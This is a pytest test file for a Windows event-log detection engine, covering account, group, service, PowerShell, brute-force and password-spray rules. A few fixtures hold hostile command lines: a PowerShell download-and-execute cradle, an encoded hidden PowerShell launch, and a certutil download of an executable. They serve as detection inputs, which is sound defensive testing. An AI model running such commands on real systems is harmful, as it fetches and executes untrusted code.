"""Detection-engine tests: single-event rules, correlations, deduplication,
and -- most importantly -- the false positives that v1 produced."""

from __future__ import annotations

from pathlib import Path

import pytest

from config import DetectionConfig
from detections import MITRE, run_detections
from models import BASIS_EVENT_OBSERVED, severity_rank
from parsers import parse_file

SAMPLES = Path(__file__).resolve().parent.parent / "sample_logs"
CFG = DetectionConfig()


def ids(dets):
    return {d.detection_id for d in dets}


def active(events, cfg=CFG):
    return run_detections(events, cfg)[0]


def suppressed(events, cfg=CFG):
    return run_detections(events, cfg)[1]


# =========================================================================
# Single-event rules
# =========================================================================

def test_account_created(make_event):
    d = next(x for x in active([make_event(4720, username="new")]) if x.detection_id == "EVTX-4720")
    assert d.severity == "medium" and d.mitre_technique == "T1136"


def test_account_enabled(make_event):
    assert "EVTX-4722" in ids(active([make_event(4722, username="u")]))


@pytest.mark.parametrize("eid", [4728, 4732, 4756])
def test_privileged_group_add_is_high(make_event, eid):
    e = make_event(eid, raw={"MemberName": "CN=bob", "TargetUserName": "Domain Admins"})
    d = next(x for x in active([e]) if x.detection_id == "EVTX-GRPADD")
    assert d.severity == "high"
    assert d.user == "CN=bob", "v1 bug: reported the GROUP name in the user column"


def test_group_add_uses_membersid_when_membername_is_dash(make_event):
    """Real Windows writes MemberName='-' and puts the identity in MemberSid.
    '-' is truthy, so the old `or` chain never reached the SID."""
    sid = "S-1-5-21-1-2-3-1105"
    e = make_event(4732, raw={"MemberName": "-", "MemberSid": sid,
                              "TargetUserName": "Administrators"})
    d = next(x for x in active([e]) if x.detection_id == "EVTX-GRPADD")
    assert d.user == sid


def test_group_add_evidence_does_not_show_member_dash(make_event):
    e = make_event(4732, raw={"MemberName": "-", "MemberSid": "S-1-5-21-1-2-3-1105",
                              "TargetUserName": "Administrators"})
    d = next(x for x in active([e]) if x.detection_id == "EVTX-GRPADD")
    assert "Member '-'" not in d.evidence
    assert "S-1-5-21-1-2-3-1105" in d.evidence


def test_create_then_elevate_correlates_via_sid(make_event):
    sid = "S-1-5-21-1-2-3-1105"
    evs = [make_event(4720, 0, username="svc_evil", raw={"TargetSid": sid}),
           make_event(4732, 60, raw={"MemberName": "-", "MemberSid": sid,
                                     "TargetUserName": "Administrators"})]
    d = [x for x in active(evs) if x.detection_id == "CORR-NEWADMIN"]
    assert d and d[0].severity == "high" and d[0].linkage == "sid"


def test_create_then_elevate_correlates_via_name(make_event):
    evs = [make_event(4720, 0, username="svc_x"),
           make_event(4732, 60, raw={"MemberName": "CN=svc_x",
                                     "TargetUserName": "Administrators"})]
    d = [x for x in active(evs) if x.detection_id == "CORR-NEWADMIN"]
    assert d and d[0].linkage == "account"


def test_unrelated_sid_does_not_correlate(make_event):
    evs = [make_event(4720, 0, username="svc_x", raw={"TargetSid": "S-1-5-21-1-2-3-1105"}),
           make_event(4732, 60, raw={"MemberName": "-", "MemberSid": "S-1-5-21-9-9-9-4242",
                                     "TargetUserName": "Administrators"})]
    assert "CORR-NEWADMIN" not in ids(active(evs))


def test_non_privileged_group_add_is_only_medium(make_event):
    """v1 rated EVERY group add high. Adding to a normal group is routine."""
    e = make_event(4732, raw={"MemberName": "CN=bob", "TargetUserName": "Marketing-ReadOnly"})
    d = next(x for x in active([e]) if x.detection_id == "EVTX-GRPADD")
    assert d.severity == "medium"


def test_service_install_medium_by_default(make_event):
    e = make_event(7045, service_name="Ok", raw={"ImagePath": "C:\\Program Files\\App\\app.exe"})
    d = next(x for x in active([e]) if x.detection_id == "EVTX-SVC")
    assert d.severity == "medium", "ordinary software installs services constantly"


def test_service_install_high_on_suspicious_path(make_event):
    e = make_event(7045, service_name="Bad", raw={"ImagePath": "C:\\Windows\\Temp\\x.exe"})
    d = next(x for x in active([e]) if x.detection_id == "EVTX-SVC")
    assert d.severity == "high" and "suspicious path" in d.evidence


def test_scheduled_task(make_event):
    d = next(x for x in active([make_event(4698, task_name="T")]) if x.detection_id == "EVTX-4698")
    assert d.mitre_technique == "T1053.005"


def test_log_cleared_is_high(make_event):
    d = next(x for x in active([make_event(1102, username="a")]) if x.detection_id == "EVTX-1102")
    assert d.severity == "high" and d.mitre_technique == "T1070.001"


def test_suspicious_powershell_fires(make_event):
    e = make_event(4104, command_line="IEX (New-Object Net.WebClient).DownloadString('http://x')")
    d = next(x for x in active([e]) if x.detection_id == "EVTX-4104")
    assert d.severity == "high" and d.mitre_technique == "T1059.001"


def test_benign_powershell_does_not_fire(make_event):
    assert "EVTX-4104" not in ids(active([make_event(4104, command_line="Get-ChildItem C:\\Users")]))


def test_powershell_word_hidden_alone_does_not_fire(make_event):
    """v1 matched the bare word 'hidden', firing on benign scripts."""
    e = make_event(4104, command_line="Get-ChildItem -Force | Where-Object { $_.Attributes -match 'Hidden' }")
    assert "EVTX-4104" not in ids(active([e]))


def test_suspicious_process_interleaved_flags(make_event):
    e = make_event(4688, command_line="powershell.exe -nop -w hidden -enc AAAA")
    d = next(x for x in active([e]) if x.detection_id == "EVTX-4688")
    assert d.severity == "high"


def test_lolbin_maps_to_t1218(make_event):
    e = make_event(4688, command_line="certutil.exe -urlcache -split -f http://x/a.exe")
    d = next(x for x in active([e]) if x.detection_id == "EVTX-4688")
    assert d.mitre_technique == "T1218"


def test_benign_process_does_not_fire(make_event):
    assert "EVTX-4688" not in ids(active([make_event(4688, command_line="notepad.exe a.txt")]))


# =========================================================================
# Aggregation: logons are context, not one alert each
# =========================================================================

def test_logons_are_aggregated_not_one_finding_each(make_event):
    """v1 emitted one finding per logon (1,243 on a real 32k log)."""
    evs = [make_event(4625, i * 30, username="u", source_ip="10.0.0.1") for i in range(20)]
    logon_findings = [d for d in active(evs) if d.detection_id == "EVT-LOGON-FAIL"]
    assert len(logon_findings) == 1
    assert logon_findings[0].event_count == 20
    assert logon_findings[0].severity == "low"


def test_logon_context_has_no_mitre_technique(make_event):
    """A logon happening is NOT evidence of T1078/T1110. v1 claimed both."""
    d = next(x for x in active([make_event(4624, username="u")]) if x.detection_id == "EVT-LOGON-OK")
    assert d.mitre_technique == ""
    assert d.mapping_basis == BASIS_EVENT_OBSERVED


# =========================================================================
# Correlations
# =========================================================================

def test_brute_force_emits_one_finding_per_cluster(make_event):
    """v1 fired twice for one burst: 'by source IP' AND 'by account'."""
    evs = [make_event(4625, i * 10, username="admin", source_ip="9.9.9.9") for i in range(12)]
    brute = [d for d in active(evs) if d.detection_id == "CORR-BRUTE"]
    assert len(brute) == 1
    assert brute[0].severity == "high"


def test_brute_force_below_threshold_does_not_fire(make_event):
    evs = [make_event(4625, i * 10, username="a", source_ip="9.9.9.9") for i in range(3)]
    assert "CORR-BRUTE" not in ids(active(evs))


def test_many_attempts_one_account_is_bruteforce_not_spray(make_event):
    evs = [make_event(4625, i * 20, username="admin", source_ip="203.0.113.5")
           for i in range(20)]
    found = ids(active(evs))
    assert "CORR-BRUTE" in found and "CORR-SPRAY" not in found


def test_spray_separates_by_source_ip(make_event):
    """Two IPs each below threshold must not be merged into one spray."""
    evs = [make_event(4625, i * 20, username=f"u{i}", source_ip="203.0.113.1") for i in range(6)]
    evs += [make_event(4625, i * 20, username=f"v{i}", source_ip="198.51.100.1") for i in range(6)]
    assert "CORR-SPRAY" not in ids(active(evs))


def test_password_spray_detected(make_event):
    """v1 was completely blind to spraying (it grouped by SAME account)."""
    evs = [make_event(4625, i * 60, username=f"user{i}", source_ip="203.0.113.5") for i in range(12)]
    spray = [d for d in active(evs) if d.detection_id == "CORR-SPRAY"]
    assert spray and spray[0].severity == "high"
    assert spray[0].mitre_technique == "T1110.003"
    assert spray[0].user is None, "spraying targets many accounts; naming one would mislead"


def test_spray_suppresses_generic_brute_force(make_event):
    evs = [make_event(4625, i * 60, username=f"user{i}", source_ip="203.0.113.5") for i in range(12)]
    a = active(evs)
    assert "CORR-SPRAY" in ids(a)
    assert "CORR-BRUTE" not in ids(a), "spray is the precise finding; brute would duplicate it"
    assert any(d.detection_id == "CORR-BRUTE" and d.suppressed_by == "CORR-SPRAY"
               for d in suppressed(evs))


def test_remote_bruteforce_then_success_is_high(make_event):
    """The real attack must still be caught: REMOTE failures (type 3) from a
    routable IP, then a success from that same IP."""
    evs = [make_event(4625, i * 10, username="bob", source_ip="203.0.113.9",
                      logon_type="3") for i in range(4)]
    evs.append(make_event(4624, 100, username="bob", source_ip="203.0.113.9", logon_type="3"))
    d = [x for x in active(evs) if x.detection_id == "CORR-BRUTE-SUCCESS"]
    assert d and d[0].severity == "high"
    assert d[0].mitre_technique == "T1078"


def test_failed_then_success_requires_same_meaningful_source_ip(make_event):
    """Different source IP -> no correlation (v2 accepted 'same host', which on a
    single-host export was always true)."""
    evs = [make_event(4625, i * 10, username="bob", source_ip="203.0.113.9",
                      logon_type="3", host="SRV") for i in range(4)]
    evs.append(make_event(4624, 100, username="bob", source_ip="198.51.100.4",
                          logon_type="3", host="SRV"))
    assert "CORR-BRUTE-SUCCESS" not in ids(active(evs))


def test_failed_then_success_does_not_link_on_host_alone(make_event):
    """Same host, but placeholder IPs -> no linkage."""
    evs = [make_event(4625, i * 10, username="bob", source_ip="-", logon_type="3",
                      host="SRV") for i in range(4)]
    evs.append(make_event(4624, 100, username="bob", source_ip="-", logon_type="3", host="SRV"))
    assert "CORR-BRUTE-SUCCESS" not in ids(active(evs))


def test_failed_then_success_respects_window_boundary(make_event):
    """Just inside the window fires; just outside does not."""
    inside = [make_event(4625, i * 10, username="b", source_ip="203.0.113.9") for i in range(4)]
    inside.append(make_event(4624, 30 + 29 * 60, username="b", source_ip="203.0.113.9"))
    assert "CORR-BRUTE-SUCCESS" in ids(active(inside))

    outside = [make_event(4625, i * 10, username="b", source_ip="203.0.113.9") for i in range(4)]
    outside.append(make_event(4624, 30 + 31 * 60, username="b", source_ip="203.0.113.9"))
    assert "CORR-BRUTE-SUCCESS" not in ids(active(outside))


def test_failed_then_success_ignores_different_host_and_ip(make_event):
    evs = [make_event(4625, i * 20, username="jsmith", source_ip="10.0.0.9", host="HOST-A")
           for i in range(3)]
    evs.append(make_event(4624, 28800, username="jsmith", source_ip="192.168.50.4", host="HOST-Z"))
    assert "CORR-BRUTE-SUCCESS" not in ids(active(evs))


def test_logon_then_service_correlates_and_suppresses_child(make_event):
    evs = [make_event(4624, 0, username="admin"),
           make_event(7045, 60, service_name="X", raw={"ImagePath": "C:\\Temp\\x.exe"})]
    a = active(evs)
    assert "CORR-LOGON-SVC" in ids(a)
    assert "EVTX-SVC" not in ids(a), "the correlation already reports this install"
    assert any(d.detection_id == "EVTX-SVC" and d.suppressed_by == "CORR-LOGON-SVC"
               for d in suppressed(evs))


def test_account_then_privilege_requires_matching_member(make_event):
    evs = [make_event(4720, 0, username="svc_x"),
           make_event(4732, 60, raw={"MemberName": "CN=someone_else",
                                     "TargetUserName": "Administrators"})]
    assert "CORR-NEWADMIN" not in ids(active(evs))


def test_powershell_then_clear_is_critical(make_event):
    evs = [make_event(4104, 0, command_line="powershell -enc AAA -w hidden"),
           make_event(1102, 120, username="a")]
    d = [x for x in active(evs) if x.detection_id == "CORR-PS-CLEAR"]
    assert d and d[0].severity == "critical"


def test_powershell_then_clear_respects_window(make_event):
    """v1 had NO window: a script at 09:00 and a clear at 23:00 still correlated."""
    evs = [make_event(4104, 0, command_line="powershell -enc AAA"),
           make_event(1102, 60 * 60 * 14, username="a")]      # +14h
    assert "CORR-PS-CLEAR" not in ids(active(evs))


def test_correlations_skipped_when_timestamps_missing(make_event):
    """Undated events cannot correlate -- the CLI must warn (see test_cli)."""
    from models import NormalizedEvent
    evs = [NormalizedEvent(event_id=4625, username="u", source_ip="1.1.1.1") for _ in range(12)]
    assert "CORR-BRUTE" not in ids(active(evs))


# =========================================================================
# Config / allow-lists
# =========================================================================

def test_allowlisted_ip_suppresses_brute_force(make_event):
    cfg = DetectionConfig(allowlist_source_ips=["10.0.0.50"])
    evs = [make_event(4625, i * 10, username="svc", source_ip="10.0.0.50") for i in range(15)]
    assert "CORR-BRUTE" not in ids(active(evs, cfg))


def test_custom_threshold_changes_behavior(make_event):
    cfg = DetectionConfig(brute_force_medium=3, brute_force_high=4)
    evs = [make_event(4625, i * 10, username="a", source_ip="2.2.2.2") for i in range(4)]
    d = [x for x in active(evs, cfg) if x.detection_id == "CORR-BRUTE"]
    assert d and d[0].severity == "high"


# =========================================================================
# Whole-sample behavior
# =========================================================================

def test_suspicious_sample_produces_high_findings():
    a = active(parse_file(SAMPLES / "suspicious_sample.json"))
    assert any(severity_rank(d.severity) >= severity_rank("high") for d in a)


def test_benign_sample_has_no_medium_or_higher():
    a = active(parse_file(SAMPLES / "benign_sample.json"))
    assert all(severity_rank(d.severity) < severity_rank("medium") for d in a)


def test_real_shaped_utf16_fixture_detects_the_chain():
    """End-to-end on the realistic Windows fixture that v1 could not even read."""
    a = active(parse_file(SAMPLES / "wevtutil_security_utf16.xml"))
    found = ids(a)
    assert "CORR-BRUTE" in found
    assert "CORR-BRUTE-SUCCESS" in found
    assert "CORR-LOGON-SVC" in found
    assert "EVTX-1102" in found
    assert all(d.timestamp is not None for d in a if d.detection_id.startswith("CORR"))


def test_suppression_reduces_noise_on_suspicious_sample():
    a, s = run_detections(parse_file(SAMPLES / "suspicious_sample.json"), CFG)
    assert s, "correlations should subsume some single-event findings"
    assert len(a) < 19, "findings must not exceed the event count (v1 produced 25 from 19)"


def test_every_finding_has_guidance_and_valid_mitre():
    a = active(parse_file(SAMPLES / "suspicious_sample.json"))
    for d in a:
        assert d.recommended_first_step and d.investigation_steps
        assert d.severity_reason and d.confidence_reason
        if d.mitre_technique:
            assert d.mitre_technique in MITRE
            assert d.mapping_basis in ("event_observed", "technique_possible", "technique_likely")


def test_findings_are_time_sorted():
    a = active(parse_file(SAMPLES / "suspicious_sample.json"))
    times = [d.timestamp for d in a if d.timestamp]
    assert times == sorted(times)


def test_every_mitre_entry_is_reachable_by_some_rule():
    """The MITRE table must not advertise coverage the tool cannot produce.

    Four entries (T1027, T1140, T1550.002, T1558.004) once sat in the table
    without any rule able to emit them. An interviewer asking "show me the rule
    behind your AS-REP roasting mapping" would have found nothing.
    """
    import re
    from pathlib import Path

    from detections import MITRE
    source = Path(__file__).resolve().parent.parent / "detections.py"
    text = source.read_text(encoding="utf-8")
    table_start = text.index("MITRE = {")
    table_end = text.index("}", table_start)
    rule_code = text[:table_start] + text[table_end:]
    referenced = set(re.findall(r'"(T\d{4}(?:\.\d{3})?)"', rule_code))

    unreachable = sorted(set(MITRE) - referenced)
    assert not unreachable, (
        f"MITRE entries no rule can emit: {unreachable}. Either wire them to a "
        "rule or remove them -- the table must not overstate coverage."
    )


def test_every_emitted_technique_is_defined_in_the_table():
    """The reverse guard: no rule may emit a technique with no name/tactic."""
    import re
    from pathlib import Path

    from detections import MITRE
    source = Path(__file__).resolve().parent.parent / "detections.py"
    text = source.read_text(encoding="utf-8")
    table_start = text.index("MITRE = {")
    table_end = text.index("}", table_start)
    rule_code = text[:table_start] + text[table_end:]
    for technique in set(re.findall(r'"(T\d{4}(?:\.\d{3})?)"', rule_code)):
        assert technique in MITRE, f"{technique} emitted but not defined in MITRE"
